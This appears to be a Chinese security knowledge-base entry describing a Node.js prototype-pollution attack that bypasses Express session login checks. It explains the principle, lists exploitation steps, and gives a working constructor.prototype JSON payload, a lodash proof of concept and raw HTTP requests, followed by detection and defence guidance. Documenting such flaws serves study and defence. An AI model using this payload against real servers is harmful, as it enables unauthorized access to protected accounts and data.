---
id: web-nodejs-prototype-pollution-inherited-auth-flag-bypass
title: 原型污染使未定义鉴权字段继承真值：污染 Object.prototype.login/userid 绕过 session 登录校验
type: scenario
domain: web
path: web/nodejs/prototype-pollution
technique: prototype-pollution-inherited-auth-flag-truthy-bypass
tags:
- nodejs
- prototype-pollution
- auth-bypass
- session
- express
- logic-flaw
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1213
  verified_at: '2026-12-14T04:42:36+08:00'
  notes: 已对照原文全文与4张图片核对：解法3向add提交constructor.prototype.login/userid载荷满6次合并后，未定义session字段沿原型链继承真值绕过auth中间件；图03为defaultsDeep污染后a.login为true的REPL佐证，图04为攻击者页面收到flag。PoC未执行
url: /docs/web/nodejs/prototype-pollution/web-nodejs-prototype-pollution-inherited-auth-flag-bypass/
draft: false
kb_aliases:
- 原型污染登录绕过
- session 字段原型继承
- 未定义属性鉴权绕过
- prototype pollution auth bypass
- req.session.login 继承
- 真值判断鉴权污染
---

## 一句话结论

当鉴权中间件用 `if(!req.session.login || !req.session.userid)` 这类“字段为真才放行”的判断，且 session 对象最终继承自 `Object.prototype` 时，攻击者通过原型污染写入 `login=true`、`userid=1`，所有尚未设置这些字段的会话都会沿原型链读到真值，未登录请求直接通过认证进入受保护路由。

## 原理

- JavaScript 读取对象属性时先查自有属性，再沿 `__proto__` 链向上查找。Express/express-session 的 `req.session` 是普通对象（Session 实例），其原型链最终指向 `Object.prototype`。
- 正常未登录会话中，`req.session.login`、`req.session.userid` 并不存在，读取结果为 `undefined`；鉴权代码 `if(!req.session.login || !req.session.userid) { res.redirect('/login') }` 因此成立并拦截请求。
- 一旦 `Object.prototype.login = true`、`Object.prototype.userid = 1` 被污染，`req.session.login` 的属性查找沿原型链命中 `true`，`!true` 为假，条件短路为假，直接 `next()` 放行——原本“字段缺失即拒绝”的语义变成“字段缺失即继承攻击者写入的真值”。
- 污染入口通常是服务端把用户 JSON 交给深合并函数：`lodash.merge`/`defaultsDeep`（CVE-2019-10744 等旧版本）、`qs` 解析后的 merge、自研递归合并等。payload `{"constructor":{"prototype":{"login":true,"userid":1}}}` 或 `{"__proto__":{"login":true,"userid":1}}` 在合并后写入共享原型。
- 污染是进程级、跨会话的：攻击者在自己请求里完成污染后，任何未登录客户端访问受保护路由都会命中继承值，等于全局关闭了该鉴权检查。
- 成立的关键是鉴权读取的字段在对象自身上“不存在”而不是“被显式置为 false”。若登录/登出逻辑会把 `req.session.login = false` 显式写入，自有属性会遮蔽原型，本手法失效。

## 触发条件

- Node.js/Express（或任意 JS 服务端）存在原型污染原语，攻击者可写入 `Object.prototype`；
- 鉴权中间件读取 session/用户对象的字段做真值判断（`if(!req.session.login)`、`if(req.user.isAdmin)` 等），且没有用 `hasOwnProperty` 校验字段归属；
- 未登录状态下这些字段确实未定义（不在对象自身上）；
- 污染后攻击者能访问至少一个受该中间件保护的路由。

## 利用步骤

1. 未登录访问受保护路由，确认 302 跳转 `/login`，说明存在基于字段真值的鉴权。
2. 找到接收 JSON 并做深合并的接口（注册、添加数据、配置保存等）；若业务要求累计多次提交才合并，按计数逻辑提交到阈值。
3. 提交污染载荷：
   ```json
   {"constructor": {"prototype": {"login": true, "userid": 1}}}
   ```
4. 使用未登录的会话直接访问受保护路由，观察不再 302，页面/接口按已登录处理；随后按业务继续操作（进后台、添加数据等）。
5. 本地验证污染语义：`_.defaultsDeep({}, {"constructor":{"prototype":{"login":true}}}); console.log({}.login) // true`，再模拟 `const s = {}; if(!s.login) redirect(); else next();`。

## PoC

污染写入（lodash 旧版本环境）：

```javascript
const _ = require('lodash');
_.defaultsDeep({}, {"constructor":{"prototype":{"login":true,"userid":1}}});
const session = {};                    // 模拟未登录 req.session
console.log(session.login, session.userid);   // true 1
if (!session.login || !session.userid) {
  console.log('redirect to /login');           // 不再执行
} else {
  console.log('auth passed');                  // 实际进入
}
```

HTTP 形态：

```http
POST /add HTTP/1.1
Host: target
Content-Type: application/json

{"constructor":{"prototype":{"login":true,"userid":1}}}
```

随后不带登录态请求受保护路由：

```http
GET /admin HTTP/1.1
Host: target
Cookie: connect.sid=<未登录的新会话>
```

## 变体与关联

- 污染字段随业务命名变化：`isAdmin`、`role`、`authenticated`、`level`、`vip` 等任何被真值判断读取、且默认未定义的属性都可成为目标。
- [[web-nodejs-prototype-pollution-filter-bypass]]：`constructor.prototype`、Unicode 转义等绕过只过滤 `__proto__` 的输入层校验。
- [[web-nodejs-prototype-pollution-merge-json-parse]]：深合并 + `JSON.parse` 自有 `__proto__` 键的污染原语。
- [[web-nodejs-prototype-pollution-set-value-admin-property-check-bypass]]：同类“污染绕过校验”的另一形态（查表比较读到继承值）。
- [[web-generic-auth-nodejs-prototype-chain-login-bypass]]：不依赖污染的相邻缺陷（用户名命中 `Object.prototype` 方法键 + 省略密码）。
- 边界：鉴权用 `Object.prototype.hasOwnProperty.call(session,'login')`、session 字段总被显式初始化为 false、目标对象用 `Object.create(null)`、或污染入口被过滤时链断。

## 检测与防御

- 检测：请求体出现 `__proto__`、`constructor`+`prototype` 组合；未登录会话访问受保护路由却返回 200/正常数据；同一进程内所有会话的鉴权状态同时“变真”。
- 防御：鉴权字段在会话创建时显式初始化为 false 并用自有属性判断；`Object.prototype.hasOwnProperty.call(req.session, 'login')`；拒绝/过滤原型键；升级 lodash 等合并库；`Object.freeze(Object.prototype)` 兜底；以服务端会话存储为准，不信任继承属性。
- 响应：重启 Node 进程清除污染，审查污染入口接口的访问日志，轮换会话密钥。
